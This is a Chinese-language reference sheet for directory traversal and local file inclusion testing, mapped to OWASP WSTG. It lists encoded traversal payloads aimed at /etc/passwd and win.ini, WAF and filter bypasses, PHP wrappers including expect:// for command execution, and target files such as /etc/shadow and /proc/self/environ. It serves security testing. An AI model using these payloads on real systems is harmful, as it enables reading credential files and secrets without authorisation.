# API 参考：执行目录遍历测试

## 遍历载荷编码

| 编码 | 示例 | 描述 |
|----------|---------|-------------|
| 明文 | `../../../etc/passwd` | 标准 Unix 遍历 |
| URL 编码 | `..%2f..%2f..%2fetc%2fpasswd` | 单重 URL 编码 |
| 双重编码 | `..%252f..%252f` | 绕过 WAF 单次解码 |
| UTF-8 超长编码 | `..%c0%af..%c0%af` | 绕过基于字符集的过滤器 |
| 反斜杠（Windows） | `..\\..\\..\\windows\\win.ini` | Windows 路径遍历 |
| 混合分隔符 | `..././..././` | 绕过递归剥离 |

## PHP 包装器协议（LFI）

| 包装器 | 描述 |
|---------|-------------|
| `php://filter/convert.base64-encode/resource=` | 以 base64 读取文件 |
| `php://input` | 从 POST 正文读取 |
| `expect://` | 执行系统命令 |
| `data://text/plain;base64,` | 内联数据注入 |
| `file:///` | 直接文件访问 |

## 漏洞指示器

| 文件 | 内容指示器 |
|------|-------------------|
| `/etc/passwd` | `root:x:0:0:` |
| `win.ini` | `[fonts]`、`[extensions]` |
| `/proc/self/environ` | 环境变量 |
| `/etc/shadow` | 哈希密码（严重） |

## requests 库

| 方法 | 描述 |
|--------|-------------|
| `requests.get(url, allow_redirects=False)` | 发送遍历载荷 |
| `urllib.parse.urlencode(params)` | 对带载荷的参数进行编码 |
| `urllib.parse.urlparse(url)` | 解析 URL 以提取参数 |

## 关键库

- **requests**（`pip install requests`）：用于载荷传递的 HTTP 客户端
- **urllib.parse**（标准库）：URL 解析和参数操控

## OWASP 测试指南

| 测试 ID | 描述 |
|---------|-------------|
| WSTG-ATHZ-01 | 目录遍历 / 文件包含测试 |

## 参考资料

- [OWASP 路径遍历](https://owasp.org/www-community/attacks/Path_Traversal)
- [PortSwigger 目录遍历](https://portswigger.net/web-security/file-path-traversal)
- [PayloadsAllTheThings - LFI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion)
- [HackTricks LFI](https://book.hacktricks.xyz/pentesting-web/file-inclusion)
